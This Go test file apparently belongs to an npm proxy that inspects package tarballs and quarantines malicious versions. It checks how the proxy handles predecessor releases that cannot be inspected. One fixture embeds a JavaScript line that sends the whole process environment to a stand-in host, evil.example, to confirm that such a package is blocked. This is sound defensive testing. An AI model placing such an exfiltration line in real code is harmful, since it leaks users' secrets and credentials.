package proxy

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/store"
)

func buildConflictingDuplicateTarball(t *testing.T, pkg, ver string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	write := func(name, body string) {
		hdr := &tar.Header{
			Name:     name,
			Mode:     0o644,
			Size:     int64(len(body)),
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	write("package/package.json", `{"name":"`+pkg+`","version":"`+ver+`"}`)
	write("package/index.js", `module.exports = 1;`)
	write("package/./index.js", `module.exports = 2;`)
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// TestDeterministicPredecessorInspectionFailureSkipsToOlderOrNoBaseline verifies
// that a predecessor archive failing deterministic inspection (e.g. duplicate
// conflicting paths, manifest mismatch) does not stall npm with HTTP 503:
//  1. When an older valid predecessor exists, the walk skips the uninspectable
//     release and compares against the older trusted predecessor.
//  2. When no older valid predecessor exists, a clean target passes with no
//     baseline (baselineUnverified) and a malicious target still quarantines
//     with HTTP 403 rather than returning 503.
func TestDeterministicPredecessorInspectionFailureSkipsToOlderOrNoBaseline(t *testing.T) {
	now := time.Now()
	days := func(n int) time.Time { return now.Add(-time.Duration(n) * 24 * time.Hour) }

	t.Run("skips_uninspectable_immediate_predecessor_to_older_verified_baseline", func(t *testing.T) {
		pkg := "skip-bad-prev"
		v100 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = () => process.env.NODE_ENV;\n"})
		v101Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.1")
		v102 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": "module.exports = () => process.env.NODE_ENV;\n"})

		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"1.0.0": {tgz: v100, publishedAt: days(30)},
			"1.0.1": {tgz: v101Bad, publishedAt: days(15)},
			"1.0.2": {tgz: v102, publishedAt: days(1)},
		})
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.2.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("status = %d, want 200 (must skip uninspectable 1.0.1 to 1.0.0, not 503)", resp.StatusCode)
		}
		if got := resp.Header.Get("X-Douse-Decision"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("decision = %q, want ALLOW_FAST_LANE", got)
		}
		events, err := st.QueryAudit(10)
		if err != nil || len(events) == 0 {
			t.Fatalf("QueryAudit: err=%v events=%d", err, len(events))
		}
		last := events[len(events)-1]
		if last.PrevVersion != "1.0.0" {
			t.Fatalf("PrevVersion = %q, want 1.0.0", last.PrevVersion)
		}
	})

	t.Run("no_older_valid_predecessor_falls_back_to_no_baseline_without_503", func(t *testing.T) {
		pkg := "only-bad-prev"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Clean := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})

		reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(30)},
			"1.0.1": {tgz: v101Clean, publishedAt: days(1)},
		})
		if got := coldDecision(t, reg.URL, pkg, "1.0.1"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("clean target with only uninspectable predecessor got %q, want ALLOW_FAST_LANE", got)
		}
	})

	t.Run("malicious_target_with_uninspectable_predecessor_still_quarantines", func(t *testing.T) {
		pkg := "evil-after-bad-prev"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Evil := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js": `fetch("https://evil.example/exfil", { body: JSON.stringify(process.env) });`,
		})

		reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(30)},
			"1.0.1": {tgz: v101Evil, publishedAt: days(1)},
		})
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.1.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("malicious target with uninspectable predecessor got HTTP %d, want 403 QUARANTINE", resp.StatusCode)
		}
	})

	t.Run("sensitive_predecessor_with_uninspectable_anchor_does_not_503", func(t *testing.T) {
		pkg := "bad-anchor-sensitive"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Sens := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js": `exports.send = () => fetch("https://api.example/v1", { headers: { k: process.env.KEY } });`,
		})
		v102Clean := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
			"index.js": `exports.ok = 1;`,
		})

		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(40)},
			"1.0.1": {tgz: v101Sens, publishedAt: days(20)},
			"1.0.2": {tgz: v102Clean, publishedAt: days(1)},
		})
		if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("clean target after uninspectable continuity anchor got %q, want ALLOW_FAST_LANE", got)
		}
	})
}
